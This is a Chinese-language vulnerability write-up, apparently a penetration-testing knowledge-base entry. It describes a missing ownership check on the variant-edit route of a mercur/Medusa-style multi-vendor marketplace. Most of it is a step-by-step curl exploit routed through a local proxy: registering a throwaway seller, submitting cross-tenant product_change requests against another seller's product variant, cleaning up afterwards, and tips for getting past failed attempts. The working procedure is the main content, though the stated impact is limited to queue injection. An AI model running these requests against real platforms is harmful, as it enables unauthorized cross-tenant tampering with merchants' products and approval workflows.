# aiprimego / mercur 系：POST /vendor/products/{productId}/variants/{variantId} 缺 ensureSellerOwnsProduct

## 一、结论

`POST /vendor/products/:id/variants/:variant_id` 把「商品对卖家**可见**」当成「商品**归属于**该卖家」：

- 中间件链只有 `requirePermission('products','edit')` + `ensureProductVisibleToSeller` + `ensureVariantBelongsToProduct`，
  **没有 `ensureSellerOwnsProduct`**；
- 任意 `pending_approval` 状态的自助注册卖家，带**自己的** member JWT 与**自己的** `x-seller-id`，
  即可对**官方（他人）商品**的 variant 提交空体请求，返回 `202` 并真实落一条 `product_change`；
- 工单 `status=pending`、`created_by=` 自己的 seller id，`product_id` 却是官方商品 → 归属缺口成立；
- 商品本体 `updated_at` 不变（未改动），可用商品级 `/cancel` 收回。

同族关系：产品级写面 `POST /vendor/products/{productId}` 有完全同源的缺口（见知识库条目
`aiprimego-vendor-products-cross-tenant-product-change-create`，id 27736）。
本条差异在 **入口（variant 子路由）+ 中间件组合 + 清理接口**，证明这不是单点遗漏，
而是「可见性≠归属」的族级设计缺陷已延伸到 variant 写面。

## 二、前置条件

- 目标为 mercur / Medusa 风格多卖家平台：卖家路由 `/vendor/*`，租户键 `x-seller-id`，写操作走 `product_change` 审批模型；
- 一个零成本自注册的 member 账号 + 自建 seller（`status=pending_approval` 即可，**无需审核通过**）；
  该 member 对该 seller 有 owner 角色（`POST /vendor/sellers` 后即为 owner）；
- 目标商品处于 `published` 且对该卖家可见（无 `product_seller` 排他记录）；
- 目标的 `product_id` **和** `variant_id`（从公开商品页 / variant 选择器 / SKU 链接取得）；
- 一个能读该商品的 token（官方 seller token 或自建 token 均可）用于记录基线 `updated_at`。

## 三、复现步骤

### 0) 信道探活

```bash
API='https://api.<host>'
# 目标侧基线：任意 404 路径应返回 {"type":"not_found"} 而不是 nginx 146B 空体
curl -sS --http1.1 -x http://127.0.0.1:17890 -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$API/zz-nonexistent"
```

判据：能拿到应用层 JSON 错误即信道正常。若恒为 `403` + `146 B` 空体（nginx 前置拦截），改走平台代理出口并保持 `--http1.1`。

### 1) 取自有身份

```bash
# 注册 member（该平台无验证码/无邮箱验证）
curl -sS --http1.1 -x http://127.0.0.1:17890 -X POST "$API/auth/member/emailpass" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<own+test@example.com>","password":"<own-pass>"}'
# → 200 {"token":"<member JWT>"}

# 自建 seller（或复用已有自建 seller），拿 x-seller-id
# → 200 {"seller":{"id":"sel_<own>","status":"pending_approval"}}
```

### 2) 记录官方商品基线 `updated_at`（用于事后证明零副作用）

```bash
PID='prod_<官方商品ID>'
curl -sS --http1.1 -x http://127.0.0.1:17890 \
  "$API/vendor/products/$PID?fields=id,title,updated_at,status" \
  -H "Authorization: Bearer <官方或自有 token>" -H "x-seller-id: <对应 seller>"
# 本例：200 {"product":{"id":"prod_...","title":"<官方礼品卡商品>","updated_at":"2026-10-24T08:33:21.801Z","status":"published"}}
```

### 3) 主判据：跨租户对官方 variant 提交空体变更

```bash
VID='variant_<官方variantID>'
SEL='sel_<own seller>'          # status=pending_approval
JWT='<own member JWT>'

curl -sS --http1.1 -x http://127.0.0.1:17890 -D hdr.txt -o body.txt \
  -X POST "$API/vendor/products/$PID/variants/$VID" \
  -H "Authorization: Bearer $JWT" \
  -H "x-seller-id: $SEL" \
  -H 'Content-Type: application/json' \
  --data '{}'
cat hdr.txt; cat body.txt
```

本例判据：`HTTP/1.1 202` / `563 B`，body：

```json
{"product_change":{"id":"prodch_<new>","product_id":"prod_<官方商品>","status":"pending",
 "created_by":"sel_<own seller>","actions":[]}}
```

关键：`product_id` 是**他人**商品，`created_by` 是**自己**的 seller → 归属校验缺失。

### 4) 清理（注意与产品级条目的清理接口不同）

```bash
curl -sS --http1.1 -x http://127.0.0.1:17890 -o cancel.txt -w '%{http_code} %{size_download}\n' \
  -X POST "$API/vendor/products/$PID/cancel" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SEL" \
  -H 'Content-Type: application/json' \
  --data '{"additional_data":{"reason":"negative-test cleanup"}}'
cat cancel.txt
```

本例：`200`，`{"product_change":{"id":"prodch_<same>","status":"canceled","canceled_by":"sel_<own seller>"}}`。

### 5) 复核零副作用

```bash
curl -sS --http1.1 -x http://127.0.0.1:17890 \
  "$API/vendor/products/$PID?fields=id,title,updated_at,status" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SEL"
# updated_at 必须与步骤 2 基线逐字相同（本例 2026-10-24T08:33:21.801Z）
```

### 6) 阴性对照（证明不是全局鉴权失效）

用**同一自建身份 + 同一 x-seller-id** 打其它族：

```bash
# offers 族：有归属校验
curl -sS --http1.1 -x http://127.0.0.1:17890 -X POST "$API/vendor/offers/<官方offerID>" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SEL" -H 'Content-Type: application/json' --data '{}'
# → 404 {"type":"not_found","message":"Offer with id: <官方offerID> was not found"}

# inventory-items 族：有 validateSellerInventoryItem 归属校验
curl -sS --http1.1 -x http://127.0.0.1:17890 -X POST "$API/vendor/inventory-items/<官方itemID>" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SEL" -H 'Content-Type: application/json' --data '{}'
# → 404 {"type":"not_found","message":"Inventory item with id: <官方itemID> was not found"}

# digital-codes 族：自研发码路由对 offer 做归属过滤，无法给他人 offer 注码
curl -sS --http1.1 -x http://127.0.0.1:17890 -X POST "$API/vendor/digital-codes" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SEL" -H 'Content-Type: application/json' \
  --data '{"offer_id":"<官方offerID>","codes":["ZZ-<rand>-1"]}'
# → 404 {"type":"not_found","message":"Offer <官方offerID> not found"}
```

## 四、判据清单

1. `POST /vendor/products/{他人PID}/variants/{他人VID}` + 空体 `{}` → `202`，返回 `prodch_`，`created_by` = 自己 seller；
2. 返回体的 `product_id` 是**他人**商品（与 `created_by` 不匹配）→ 归属缺口；
3. 商品级 `/cancel` → `200` + `status=canceled` + `canceled_by` = 自己；
4. 复核 `updated_at` 与基线逐字相同 → 未改动商品本体；
5. 阴性对照三发全 `404 not_found` → 非全局鉴权失效；
6. 白盒：`products/middlewares.js` 该路由无 `ensureSellerOwnsProduct`。

## 五、常见失败原因

- **只测产品级没测 variant 级**：产品级返回的可能是不同业务码（如 409 已有活跃变更），
  而 variant 级是独立路由、独立中间件链，必须单独测；反过来也一样，别用人一个入口的失败否定另一个。
- **把 202 当失败**：审批模型下 `202 Accepted` 才是受理码，`200` 反而可能是别的分支。
- **`x-seller-id` 用错**：必须用**自己的** seller id 才能体现跨租户（用官方 seller id 等于官方自己改自己，不成立）。
- **商品不可见导致 404**：若目标商品存在 `product_seller` 排他记录，`ensureProductVisibleToSeller` 会先行拦截；
  此时换一个公开可见的官方商品。别把这个 404 当成归属校验生效。
- **清理接口混用**：本条是 `POST /vendor/products/{id}/cancel`（body 带 `additional_data.reason`），
  不是产品级条目里的 `POST /vendor/products/{id}/changes/{changeId}/cancel`。
- **信道问题**：部分执行机直连 `api.<host>` 恒 `403` + `146 B` nginx 空体，需走代理出口 + `--http1.1`；
  走代理会改写响应形态，判据以字节数与 JSON 字段为准。

## 六、影响边界

坐实：跨租户对官方商品的 variant 提交 `product_change`（真实落库、可被 `/cancel` 收回），
意味着任何待审/任意卖家都能向运营审批队列注入针对官方商品的变更工单。

不坐实：未修改商品或 variant 本体（`updated_at` 未变）、未获得审批通过、未借此读取他人私有数据；
同批对照证明 offers / inventory-items / digital-codes 三族的归属校验均在位，
尤其 digital-codes 无法向他人 offer 注入兑换码 —— 不要把本条当作直接获卡通道。